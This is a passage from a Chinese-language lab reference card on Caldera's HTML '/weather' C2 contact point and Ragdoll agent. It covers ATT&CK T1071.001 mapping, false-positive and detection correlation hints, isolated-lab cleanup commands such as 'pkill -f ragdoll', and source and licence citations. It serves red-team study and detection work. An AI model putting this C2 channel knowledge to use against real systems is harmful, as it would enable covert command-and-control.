- **ATT&CK 与误报**：HTML 接触点使用 HTTP 页面承载控制交互，对应 **`T1071.001` Application Layer Protocol: Web Protocols**（Command and Control 战术，<https://attack.mitre.org/techniques/T1071/001/>）；`Ragdoll` YAML 第 5–7 行也标注 `attack_id: T1071.001`。库内 [检测映射.md](../../C2流量与协议特征/检测映射.md) 的“HTML `/weather` 页面接触点”行同样标注该技术（静态推导、未实测），本卡沿用并链接该映射。误报面：正常天气/监控站点、健康检查、`/weather` 静态页、企业代理伪装的周期请求；需先确认该路径是否为业务页面，再用“周期 + 请求体 Base64 JSON + 页面内 Base64 响应 + 主机 `ragdoll.py`/Python 进程”多源关联。库内没有 Caldera HTML 专用 Sigma/Suricata/Zeek 规则，规则名、阈值与字段落点写卡时回填；规则目录见 [Sigma 规则 README](../../../../检测响应/Sigma规则/README.md)，流量规则语法可参考 [Suricata 规则语法与测试导读](../../../../检测响应/网络入侵检测/Suricata官方手册/规则语法与测试导读.md)。

## 清理与回滚

本卡未在编写环境启动 Caldera 或修改系统；自检脚本只在内存中运行（读取可选配置、写 `stderr`/`stdout`），以下步骤用于在隔离虚拟机/一次性目录实际部署后的清理：

- **自检临时产物**：删除另存的 `html_contact_check.py`、`__pycache__`/`.pyc`、临时 `cskf.json`、重定向得到的 `verify.jsonl` 或 `stderr` 记录；若设置过 `CSKF_CONFIG`、`CSKF_C2_HOST`、`CSKF_HTML_CONTACT_PATH`、`CSKF_WEATHER_TEMPLATE`、`CSKF_AGENT_PAW`、`CSKF_LOG_LEVEL`，在 Bash 执行 `unset` 或 PowerShell `Remove-Item Env:CSKF_*`，并核对 `Get-ChildItem Env:CSKF_*`/`env | grep '^CSKF_'` 无残留。不要把自检日志或真实输出提交入库。
- **停止 Caldera 与测试客户端**：在运行 `server.py` 的隔离终端按 `Ctrl+C`，只核对自己启动的进程 `pgrep -af 'server.py|ragdoll.py'`；在测试 agent 虚拟机内执行授权的清理（如 `pkill -f ragdoll`）或直接回滚快照，随后删除下载的 `ragdoll.py` 与临时目录。不要对宿主机执行宽泛 `pkill`。
- **监听、模板与配置恢复**：确认上游服务端口不再监听（示例 `ss -lntup | grep ':8888\b'`，Windows 用 `Get-NetTCPConnection -LocalPort 8888 -ErrorAction SilentlyContinue`）；若为 HTTPS 添加过反向代理，一并停止并删除自建配置；恢复 `conf/local.yml`（或部署前备份）与 `weather.html`/`app.contact.html` 改动，删除测试生成的 agent/link/结果记录或直接回滚虚拟机快照；清除为测试新增的防火墙放行规则、代理、DNS/hosts 条目。
- **凭据与复验**：`contact_html` 本身不校验令牌，若部署环境仍配置过 `users`、`api_key_*`、`encryption_key`、`crypt_salt` 等测试值，应删除或轮换且不入库、不写日志；复验 `python3 html_contact_check.py --selftest` 退出 0、端口无残留、`CSKF_*` 环境变量清空、临时脚本/日志/配置/下载文件均已删除；未部署时无需清理系统状态。

## 来源与许可

### 库内文件与上游原文

- 上游原文（Apache Caldera / 原 MITRE Caldera）：[README.md](../../Caldera/README.md)、[contact_html.py](../../Caldera/app/contacts/contact_html.py)（32 行）、[contact_http.py](../../Caldera/app/contacts/contact_http.py)（38 行，对照）、[contact_svc.py](../../Caldera/app/service/contact_svc.py)（`handle_heartbeat` 第 57–93 行、`_sanitize_paw` 第 106–112 行、`_stop_c2_channel` 第 171–173 行、`_get_instructions`/`_convert_link_to_instruction` 第 175–198 行）、[c_agent.py](../../Caldera/app/objects/c_agent.py)（第 115–121、175–176 行）、[planning_svc.py](../../Caldera/app/service/planning_svc.py)、[c_operation.py](../../Caldera/app/objects/c_operation.py)、[c_link.py](../../Caldera/app/objects/secondclass/c_link.py)、[c_result.py](../../Caldera/app/objects/secondclass/c_result.py)、[default.yml](../../Caldera/conf/default.yml)（第 14–15、45 行）、[agents.yml](../../Caldera/conf/agents.yml)（第 5–12 行）、[requirements.txt](../../Caldera/requirements.txt)（第 1、2、7 行）、[LICENSE](../../Caldera/LICENSE)、[NOTICE](../../Caldera/NOTICE)。
- 上游版本：仓库 `https://github.com/mitre/caldera`（发布页为 `https://github.com/apache/caldera`），固定提交 `c6de8f6ae31e4913e7fe7903cf04e6923bb0296b`，取得日期 2026-12-20；来源范围与许可依据见 [来源说明](../../../../参考资料/来源说明/红队与对抗/控制通道与远程任务.md)，逐文件哈希见 [校验清单.sha256](../../校验清单.sha256)。许可为 Apache License 2.0；本库快照未包含 `templates/weather.html`、`server.py`、`BaseWorld` 相关实现与 `ragdoll.py`，相关缺口已在正文逐处标明。
- Stockpile：[Ragdoll ability](../../Stockpile/data/abilities/command-and-control/0ab383be-b819-41bf-91b9-1bd4404d83bf.yml)（第 1–26 行）、[Stockpile LICENSE](../../Stockpile/LICENSE)、[Stockpile README](../../Stockpile/README.md)；仓库 `https://github.com/mitre/stockpile`，固定提交 `996ec41cd1c5d1c7cc09e620fc55dabe5aefd9cc`，Apache-2.0，取得日期 2026-12-20。
- 库内导读与约定：[HTTP接触点服务.md](HTTP接触点服务.md)、[部署与contact对照.md](部署与contact对照.md)、[UDP接触点.md](UDP接触点.md)、[Caldera能力链与adversary配置注释.md](../../Caldera能力链与adversary配置注释.md)、[控制通道审计隔离与停止条件.md](../../控制通道审计隔离与停止条件.md)、[C2流量与协议特征/检测映射.md](../../C2流量与协议特征/检测映射.md)、[C2流量与协议特征/机制与源码拆解.md](../../C2流量与协议特征/机制与源码拆解.md)、[控制通道与远程任务 README](../../README.md)、[代码卡 README](../README.md)、[协议与帧格式约定](../协议与帧格式约定.md)、[server/API契约](../server/API契约.md)、[公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（D02）、[数据契约](../../../../../项目文档/数据契约.md)、[写作规范](../../../../../项目文档/写作规范.md)、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-87）。

### 官方文档、标准与外部核对

| 来源 | URL | 核对内容 |
| --- | --- | --- |
| Caldera How to Build Agents | <https://caldera.readthedocs.io/en/latest/How-to-Build-Agents.html> | 接触点为独立 Python 模块；profile 以 Base64 发送；响应 `sleep/watchdog/instructions` 与指令字段（库内 [HTTP接触点服务.md](HTTP接触点服务.md) 与 [部署与contact对照.md](部署与contact对照.md) 于 2026-12-22 核对） |
| Caldera Server configuration | <https://caldera.readthedocs.io/en/readthedocs-test/Server-configuration.html> | `app.contact.*` 配置项说明；`en/latest` 同名页在 2026-12-22 返回 404，改用该可用页（同上两卡记录） |
| MITRE ATT&CK T1071.001 | <https://attack.mitre.org/techniques/T1071/001/> | Application Layer Protocol: Web Protocols，Command and Control；`Ragdoll` YAML 第 6 行亦标注 |
| RFC 4648 | <https://www.rfc-editor.org/rfc/rfc4648> | Base64 编码（心跳 profile 与响应体的文本编码基础） |
| RFC 8259 | <https://www.rfc-editor.org/rfc/rfc8259> | JSON 语法；配置不接受注释、尾随逗号与 `NaN`/`Infinity` |

### 许可

本卡文字与自检脚本为项目原创内容，采用 MIT 许可，编写日期 2026-12-23。上游 Caldera 源码摘录版权归 The Apache Software Foundation，Stockpile 版权归其发布者，均按 Apache License 2.0 在卡内引用并保留提交、LICENSE 与 NOTICE 链接；本卡未修改库内上游原文，未复制未归档的 `weather.html` 或 `ragdoll.py`。示例中的 `127.0.0.1`、`/weather`、`weather.html`、`labpaw01`、`lab-target`、`lab-user`、`badpaw`、`0f1e2d3c4b5a6978` 等均为隔离靶场占位或虚构值，不含真实 C2 地址、令牌、凭据、密钥与主机信息。

取得日期：2026-12-23。
